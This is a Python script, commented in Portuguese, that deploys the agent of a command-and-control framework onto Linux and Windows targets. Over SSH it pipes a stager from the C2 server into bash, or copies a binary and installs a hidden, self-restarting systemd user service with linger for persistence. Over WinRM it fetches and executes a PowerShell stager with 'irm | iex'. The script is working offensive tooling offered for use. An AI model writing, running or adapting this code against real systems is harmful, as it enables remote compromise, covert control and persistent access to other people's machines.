#!/usr/bin/env python3
"""
C2 Framework - Deploy do Agente no Target (Linux/Windows)

O agente JÁ NASCE configurado para conectar no C2 (IP:porta embutidos no stager/binário).
Este script APENAS ENTREGA o comando de instalação no target via SSH/WinRM.

Uso:
  # Linux via SSH (stager universal)
  python3 deploy_agent.py --c2-host 203.0.113.10 --c2-http-port 8000 --delivery-ssh root@192.168.1.50

  # Linux via SSH (binário compilado + systemd --user)
  python3 deploy_agent.py --c2-host 203.0.113.10 --c2-http-port 8000 --delivery-ssh root@192.168.1.50 --binary

  # Windows via WinRM (stager universal)
  python3 deploy_agent.py --c2-host 203.0.113.10 --c2-http-port 8000 --delivery-winrm 192.168.1.60
"""
import argparse
import subprocess
import sys
import os
from pathlib import Path

PROJECT_DIR = Path(__file__).parent
DIST_DIR = PROJECT_DIR / "dist"

def run(cmd, check=True, capture=False):
    print(f"$ {' '.join(cmd) if isinstance(cmd, list) else cmd}")
    result = subprocess.run(cmd, shell=isinstance(cmd, str), capture_output=capture, text=True)
    if result.stdout and capture:
        print(result.stdout)
    if result.stderr:
        print(result.stderr, file=sys.stderr)
    if check and result.returncode != 0:
        raise RuntimeError(f"Falhou: {cmd}")
    return result

def build_stager_url(c2_host: str, c2_http_port: int, platform: str) -> str:
    """URL do stager universal no payload server (endpoint público)."""
    return f"http://{c2_host}:{c2_http_port}/claude"

def deploy_linux_ssh(c2_host: str, c2_http_port: int, ssh_target: str, use_binary: bool):
    """Entrega via SSH: stager (curl|bash) ou binário compilado (SCP + systemd)."""
    if use_binary:
        binary = DIST_DIR / "linux" / f"c2-agent-linux-{os.uname().machine}"
        if not binary.exists():
            print(f"✗ Binário não encontrado: {binary}")
            sys.exit(1)

        remote_path = "/tmp/c2-agent"
        print(f"[+] Deploy binário Linux via SCP → {ssh_target}")
        run(["scp", str(binary), f"{ssh_target}:{remote_path}"])
        run(["ssh", ssh_target, f"chmod +x {remote_path}"])

        # systemd --user + linger
        cmds = [
            f"mkdir -p ~/.config/systemd/user",
            f"cat > ~/.config/systemd/user/c2-agent.service <<'EOF'\n[Unit]\nDescription=C2 Agent\nAfter=network-online.target\nWants=network-online.target\n\n[Service]\nType=simple\nExecStart={remote_path}\nRestart=always\nRestartSec=30\nStandardOutput=null\nStandardError=null\n\n[Install]\nWantedBy=default.target\nEOF",
            "loginctl enable-linger $USER",
            "systemctl --user daemon-reload",
            "systemctl --user enable c2-agent.service",
            "systemctl --user start c2-agent.service",
        ]
        for c in cmds:
            run(["ssh", ssh_target, c])
        print(f"[✓] Agente instalado e rodando via systemd --user em {ssh_target}")
    else:
        # Stager universal (curl | bash) — JÁ CONTÉM certs + IP:porta do C2
        stager_url = build_stager_url(c2_host, c2_http_port, "linux")
        cmd = f"curl -sL {stager_url} | bash"
        print(f"[+] Deploy stager Linux via SSH → {ssh_target}")
        print(f"    Comando remoto: {cmd}")
        run(["ssh", ssh_target, cmd])

def deploy_windows_winrm(c2_host: str, c2_http_port: int, winrm_target: str, use_binary: bool):
    """Entrega via WinRM (stager universal PowerShell)."""
    if use_binary:
        print("[!] Deploy binário Windows via WinRM não implementado (use stager)")
        sys.exit(1)

    stager_url = build_stager_url(c2_host, c2_http_port, "win")
    ps_cmd = f"irm {stager_url} | iex"
    print(f"[+] Deploy stager Windows via WinRM → {winrm_target}")
    print(f"    PowerShell: {ps_cmd}")

    winrm_user = os.environ.get("WINRM_USER", "Administrator")
    winrm_pass = os.environ.get("WINRM_PASS", "")
    run([
        "winrs", "-r", f"https://{winrm_target}:5986/wsman",
        "-u", winrm_user,
        "-p", winrm_pass,
        f"powershell -Command \"{ps_cmd}\""
    ])

def main():
    parser = argparse.ArgumentParser(
        description="Deploy C2 Agent — entrega comando de instalação no target",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__
    )
    # C2 config (onde o agente VAI CONECTAR)
    parser.add_argument("--c2-host", required=True, help="IP/host público do servidor C2 (ex: 203.0.113.10)")
    parser.add_argument("--c2-http-port", type=int, default=8000, help="Porta HTTP do payload server (ex: 8000)")

    # Delivery (como empurrar o comando no target)
    parser.add_argument("--delivery-ssh", help="user@host para SSH no target Linux (ex: root@192.168.1.50)")
    parser.add_argument("--delivery-winrm", help="host para WinRM no target Windows (ex: 192.168.1.60)")

    # Modo
    parser.add_argument("--binary", action="store_true", help="Usar binário compilado (SCP) em vez de stager universal")

    args = parser.parse_args()

    if not args.delivery_ssh and not args.delivery_winrm:
        print("✗ Um de --delivery-ssh ou --delivery-winrm é obrigatório")
        sys.exit(1)

    if args.delivery_ssh:
        deploy_linux_ssh(args.c2_host, args.c2_http_port, args.delivery_ssh, args.binary)

    if args.delivery_winrm:
        deploy_windows_winrm(args.c2_host, args.c2_http_port, args.delivery_winrm, args.binary)

if __name__ == "__main__":
    main()